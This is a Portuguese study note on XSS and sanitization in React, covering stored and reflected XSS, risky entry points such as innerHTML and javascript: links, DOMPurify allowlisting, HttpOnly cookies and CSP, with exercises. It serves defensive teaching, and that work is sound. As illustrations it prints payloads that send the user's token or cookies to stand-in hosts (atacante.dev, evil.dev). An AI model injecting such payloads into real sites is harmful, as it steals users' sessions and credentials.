---
tipo: nota
importancia: media
tempo: 40 min
revisao: 10 min
pre-requisitos:
  - "[[SQL Injection]]"
  - "[[DOM e Eventos]]"
  - "[[React]]"
proximo: "[[CSRF]]"
relacionados:
  - "[[Cabeçalhos de Segurança]]"
  - "[[Cookies e Sessions]]"
  - "[[Web Storage]]"
tags:
  - programacao/seguranca
nivel: escrito
revisado:
---

# XSS e Sanitização

> [!abstract] Por que isso importa
> No SQL Injection, o atacante injeta comando no seu banco. No XSS (*Cross-Site Scripting*), ele injeta **JavaScript na página de outros usuários**: uma bio com um script que, quando alguém abre o perfil, rouba a sessão, faz ações em nome da vítima ou mostra um login falso. O React protege por padrão, mas há várias portas que você mesmo pode abrir sem perceber.

**Ao final, você consegue:**
- explicar como um XSS acontece e o que o script injetado consegue fazer;
- reconhecer as portas de entrada: `innerHTML`, `dangerouslySetInnerHTML` e links `javascript:`;
- sanitizar HTML de usuário quando ele precisa mesmo ser exibido.

## O bilhete que vira ordem

O gancho: é o mesmo problema do SQL Injection, em outro lugar. Lá, o dado do usuário virava comando no banco; aqui, vira **código no navegador de outra pessoa**. É como um mural de recados em que alguém prega um bilhete escrito "quem ler isto, entregue a sua chave ao portador", e o mural é tão obediente que quem lê obedece.

```js
// Vulnerável: a bio do jogador é colada como HTML na página
perfil.innerHTML = `<p>${jogador.bio}</p>`;
```

Se a bio for:

```html
<img src="x" onerror="fetch('https://atacante.dev/?c=' + localStorage.getItem('token'))">
```

A imagem falha, o `onerror` roda, e o token de **quem abriu o perfil** vai pro atacante. Com o token, ele age como a vítima. Esse é o XSS **armazenado** (fica no banco e atinge todo mundo que vê). Existe também o **refletido**: o script vem num link (`/busca?q=<script>...`) que a página mostra de volta.

## O React protege, até você desligar

O React **escapa** tudo que vai entre chaves no JSX: os caracteres `<`, `>` e `"` viram texto, não tags.

```tsx
<p>{jogador.bio}</p>   // a bio maliciosa aparece como texto, inofensiva
```

As portas que você mesmo abre:

```tsx
// 1. HTML cru: o nome já avisa
<div dangerouslySetInnerHTML={{ __html: jogador.bio }} />

// 2. Link com javascript:, que o React não bloqueia em todas as versões
<a href={jogador.site}>Meu site</a>   // site = "javascript:roubar()"

// 3. Fora do React: innerHTML, document.write, insertAdjacentHTML
```

Pro link, valide o protocolo:

```ts
function urlSegura(url: string) {
  try {
    const u = new URL(url);
    return u.protocol === "https:" || u.protocol === "http:" ? u.href : undefined;
  } catch { return undefined; }
}
<a href={urlSegura(jogador.site)} rel="noopener noreferrer" target="_blank">Meu site</a>
```

> [!warning] Erro comum
> "Sanitizar" com expressão regular: remover `<script>` da bio. O XSS não precisa de `<script>`: usa `onerror`, `onload`, `<svg onload>`, `javascript:`, e variações que fogem do seu regex. Mostrar como texto é o padrão; HTML do usuário, só com uma biblioteca de sanitização.

## Quando o HTML precisa ser exibido

Às vezes o usuário precisa mesmo formatar (negrito, links, listas numa bio ou num post). Aí, passe o HTML por uma biblioteca que **remove tudo que não está numa lista permitida**, como a DOMPurify:

```ts
import DOMPurify from "dompurify";

const limpo = DOMPurify.sanitize(jogador.bio, {
  ALLOWED_TAGS: ["b", "i", "a", "p", "ul", "li"],
  ALLOWED_ATTR: ["href"],
});
<div dangerouslySetInnerHTML={{ __html: limpo }} />
```

Uma alternativa ainda mais segura: deixar o usuário escrever em [[Markdown]] e convertê-lo com uma biblioteca que gera só HTML seguro.

## Diminuir o estrago

Se mesmo assim um XSS escapar, duas defesas limitam o que ele consegue:
- **Token de login em cookie `HttpOnly`**, que o JavaScript não lê ([[Cookies e Sessions]]). No `localStorage`, qualquer script injetado o rouba ([[Web Storage]]).
- **Content Security Policy (CSP)**, um header que proíbe a página de rodar scripts de origens não autorizadas e scripts escritos dentro do HTML ([[Cabeçalhos de Segurança]]).

## Resumo

- XSS é o bilhete que vira ordem: dado do usuário rodando como JavaScript no navegador de outra pessoa.
- Armazenado (fica no banco, atinge todos) ou refletido (vem num link).
- O React escapa o que vai entre chaves; as portas são `dangerouslySetInnerHTML`, `innerHTML` e `href` com `javascript:`.
- HTML de usuário só com sanitização por lista permitida (DOMPurify); nunca com regex.
- Limite o estrago com cookie `HttpOnly` e CSP.

## Pratique

**Onde fazer:** no papel ou de cabeça; não sobra código.

### Exercícios

1. Qual destes trechos é vulnerável? (a) `<p>{bio}</p>` no React; (b) `el.textContent = bio`; (c) `el.innerHTML = bio`; (d) `<div dangerouslySetInnerHTML={{ __html: bio }} />`.
2. Por que a bio `<img src=x onerror=alert(1)>` funciona como ataque mesmo sem nenhuma tag `<script>`?
3. Um jogador cadastra o site `javascript:fetch('//evil.dev?c='+document.cookie)`. Em que situação isso vira um ataque, e como impedir?
4. O token de login está no `localStorage` e a página tem um XSS. O que o atacante consegue? E se o token estivesse num cookie `HttpOnly`?
5. A bio precisa aceitar negrito e links. Qual é o caminho seguro?

> [!success]- Gabarito
> 1. (c) e (d) são vulneráveis; (a) e (b) tratam a bio como texto.
> 2. Porque qualquer atributo de evento (`onerror`, `onload`) executa JavaScript; a imagem com endereço inválido dispara o `onerror` na hora.
> 3. Quando a página usa o site como `href` de um link e alguém clica. Impede validando o protocolo (só `http:` e `https:`) antes de usar a URL.
> 4. Com `localStorage`, o script lê o token e o envia pro atacante, que passa a agir como a vítima de qualquer lugar. Com `HttpOnly`, o script não lê o token (ainda pode fazer requisições na própria página enquanto ela está aberta, mas não leva o token embora).
> 5. Sanitizar com uma biblioteca de lista permitida (DOMPurify com só `b`, `a` e `href`), ou aceitar Markdown e convertê-lo com uma biblioteca segura.

## Me teste

> [!question]- O que é XSS?
> A injeção de JavaScript numa página através de dados do usuário, fazendo o script rodar no navegador de outras pessoas que veem aquele conteúdo.

> [!question]- Qual a diferença entre XSS armazenado e refletido?
> O armazenado fica salvo (no banco) e atinge todos que veem o conteúdo; o refletido vem na própria requisição, como num link, e a página o mostra de volta.

> [!question]- Como o React protege contra XSS, e como você desliga essa proteção?
> Escapando tudo que vai entre chaves no JSX, tratando como texto; a proteção é desligada com `dangerouslySetInnerHTML`, com `innerHTML` fora do React e com URLs `javascript:` em links.

> [!question]- Por que `textContent`, visto em [[DOM e Eventos]], é seguro e `innerHTML` não?
> Porque `textContent` insere o valor como texto puro, enquanto `innerHTML` interpreta o valor como HTML, executando atributos de evento como `onerror`.

> [!question]+ Qual a melhor forma de exibir uma bio que pode conter negrito e links?
> - a) Remover `<script>` com um regex e usar `innerHTML`
> - b) Passar pela DOMPurify com uma lista de tags permitidas antes de exibir
> - c) Exibir com `dangerouslySetInnerHTML` direto, confiando no usuário
> - d) Validar no front que não tem `<script>`
>
> > [!check]- Resposta
> > **b)** A sanitização por lista permitida remove tudo que não for explicitamente aceito. O regex (a) e a checagem de `<script>` (d) deixam passar `onerror`, `<svg onload>` e outras variações.

## Conexões

**Antes:** [[SQL Injection]], [[DOM e Eventos]], [[React]] · **Depois:** [[CSRF]] · **Relacionados:** [[Cabeçalhos de Segurança]], [[Cookies e Sessions]], [[Web Storage]]
